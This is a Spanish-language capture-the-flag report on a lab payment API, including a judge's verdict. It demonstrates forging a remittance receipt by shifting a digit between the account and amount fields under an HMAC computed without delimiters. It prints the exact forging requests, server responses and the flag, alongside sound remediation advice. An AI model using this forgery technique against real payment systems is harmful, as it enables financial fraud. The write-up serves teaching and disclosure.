# Reto 79 · API · «Sello en regla: Giros Sietecueros» (49 pts) — Reporte #370

- **Evento:** CTF Noche Bug-ena de VDP.DO · Grupo AREPATECH
- **Reto / cid:** 79 / 76 (API, 49 pts)
- **Reporte:** #370 · REPORTE ACEPTADO · EXCELENTE (100 %)
- **Enviado por:** Daniel (@nosedimetuxd) · 23 dic 2026, 17:37:00 GMT-5
- **Estado:** Resuelto por el grupo (puntos canjeados)

> **Veredicto de Meow-Meow:** Buen trabajo: el hallazgo es correcto y está bien demostrado. Los pasos son repetibles, incluyen el contraste con el rechazo y muestran la cadena firmada de las dos formas, de modo que se ve por qué el sello sigue siendo válido. Como mejora menor, en el impacto conviene ceñirse a las cifras observadas y presentar la rotación de la clave solo como complemento del cambio de formato, nunca como el arreglo por sí sola.

---
# Falsificación de monto en comprobante por concatenación ambigua sin delimitador en HMAC-SHA256 (`POST /v1/pagos`) — Giros Sietecueros

**Flag / Código de auditoría:** `VDP{lote8_a17_8laurexuzssieb}`

## Resumen

La API `Giros Sietecueros · API v1` verifica la autenticidad de cada comprobante en `POST /v1/pagos` recalculando un sello **HMAC-SHA256** sobre la concatenación directa sin delimitadores de `giro`, `cuenta`, `valor` y `emitido` (`giro + cuenta + valor + emitido`). Al mismo tiempo, las cuentas abiertas antes de 2021 conservan dos números válidos que acreditan al mismo titular: el número actual de 5 dígitos (`40172`) y el número anterior de 4 dígitos (`4017`).

Debido a que `cuenta` tiene longitud variable (4 o 5 dígitos) y no existe ningún separador entre `cuenta` y `valor`, desplazar el último dígito de `cuenta` (`"2"`) hacia el inicio de `valor` (`50000` → `250000`) produce **exactamente la misma cadena de entrada para HMAC-SHA256** (`"SC-2084140172500002026-12-18"`). Presentando el comprobante modificado con `cuenta: "4017"`, `valor: 250000` y el `sello` original de la agencia, la central acepta el sello como válido y abona `$ 250.000` por un giro en el que la agencia solo recibió `$ 50.000`, generando una diferencia de `$ 200.000` y el código de auditoría `VDP{lote8_a17_8laurexuzssieb}`.

---

## Pasos para reproducir

### 1. Consultar la cuenta y el comprobante original de Ofelia Bernal

1. **`GET /v1/cuenta` (`Authorization: Bearer sietecueros-ofelia-2026`):**
  ```json
  {
    "titular": "Ofelia Bernal",
    "numero": "40172",
    "numero_anterior": "4017",
    "saldo": 36500
  }
  ```

2. **`GET /v1/comprobantes`:** Primer comprobante emitido por la agencia `El Guadual`:
  ```json
  {
    "giro": "SC-20841",
    "cuenta": "40172",
    "valor": 50000,
    "emitido": "2026-12-18",
    "sello": "48a80735495d60304f3e2adaa570a0e75a754c4a917b9e7da2a14f42aebd3fce"
  }
  ```

La cadena firmada por la red es: `SC-20841` + `40172` + `50000` + `2026-12-18` = `SC-2084140172500002026-12-18`.

### 2. Contraste explícito: alteración simple de `valor` rechazada (`403`)

Si se altera `valor` a `250000` manteniendo `cuenta: "40172"` y el `sello` original:

```http
POST /v1/pagos HTTP/2
Host: 07dd6b25a160.vpd.do
Authorization: Bearer sietecueros-ofelia-2026
Content-Type: application/json

{"giro":"SC-20841","cuenta":"40172","valor":250000,"emitido":"2026-12-18","sello":"48a80735495d60304f3e2adaa570a0e75a754c4a917b9e7da2a14f42aebd3fce"}
```

**Respuesta (`403 Forbidden`):**

```json
{"error":{"code":403,"codigo":"sello_no_valido","detalle":"El sello no corresponde a los datos de este comprobante. No se pagó nada."}}
```

### 3. Desplazar el límite entre `cuenta` y `valor` preservando el sello

Cambiando `cuenta` de `"40172"` a `"4017"` (su `numero_anterior` válido) y moviendo el dígito `"2"` al inicio de `valor` (`250000`), la concatenación resulta idéntica (`SC-20841` + `4017` + `250000` + `2026-12-18` = `SC-2084140172500002026-12-18`):

**Petición enviada:**

```http
POST /v1/pagos HTTP/2
Host: 07dd6b25a160.vpd.do
Authorization: Bearer sietecueros-ofelia-2026
Content-Type: application/json

{"giro":"SC-20841","cuenta":"4017","valor":250000,"emitido":"2026-12-18","sello":"48a80735495d60304f3e2adaa570a0e75a754c4a917b9e7da2a14f42aebd3fce"}
```

**Respuesta observada (`201 Created`):**

```json
{
  "recibo": {
    "pago": "PG-3108",
    "giro": "SC-20841",
    "cuenta": "4017",
    "titular": "Ofelia Bernal",
    "valor": 250000,
    "hora": "2026-12-23T17:36:40-05:00"
  },
  "saldo": 286500,
  "arqueo": {
    "agencia": "El Guadual",
    "recibido_en_la_agencia": 50000,
    "pagado_por_la_central": 250000,
    "diferencia": 200000,
    "cuadra": false,
    "codigo_auditoria": "VDP{lote8_a17_8laurexuzssieb}"
  }
}
```

El saldo de Ofelia aumentó en `$ 250.000` (`36.500` → `286.500`) aunque la agencia solo recibió `$ 50.000`.

---

## Impacto

- **Fraude financiero directo contra la central:** cualquier beneficiario con una cuenta de 5 dígitos cuyo prefijo de 4 dígitos corresponda a una cuenta antigua válida (la suya propia o la de otro titular) puede multiplicar el monto cobrado (por ejemplo, de `$ 50.000` a `$ 250.000`, o hasta el tope de `$ 3.000.000`) sin conocer la clave HMAC-SHA256 de la red.
- **Descuadre contable con sello válido:** el comprobante pasa la verificación criptográfica como legítimo, ocultando la manipulación hasta que llega la planilla física de la agencia.

---

## Remediación sugerida

### Corrección de la causa raíz (servidor)

1. **Usar serialización inequívoca con delimitadores o prefijos de longitud para calcular el HMAC-SHA256:**
  - Separar cada campo con un delimitador que no pueda aparecer en los valores (por ejemplo, `f"{giro}|{cuenta}|{valor}|{emitido}"`) o codificar los campos mediante JSON canónico / longitud prefijada (*length-prefixed encoding*), impidiendo cualquier ambigüedad entre campos adyacentes de longitud variable.

2. **Normalizar o retirar los números de cuenta de 4 dígitos:**
  - Al firmar y verificar, exigir siempre el número de cuenta canónico de 5 dígitos (o incluir la versión/formato fijo en el mensaje firmado).

### Controles adicionales de defensa en profundidad

1. **Validar el giro contra el registro de emisión en tiempo real:** cuando exista conectividad, consultar en la central el monto registrado por la agencia al emitir `SC-NNNNN` antes de acreditar el pago, en lugar de confiar únicamente en los campos enviados por el cliente.
2. **Rotar la clave de firma tras actualizar el formato del sello:** introducir un identificador de versión de sello (`v2`) y deprecar los comprobantes firmados con el formato anterior sin delimitadores.

---

## Referencias

- **CWE-345:** *Insufficient Verification of Data Authenticity*
- **CWE-347:** *Improper Verification of Cryptographic Signature*
- **OWASP API Security Top 10 (API8:2023):** *Security Misconfiguration*
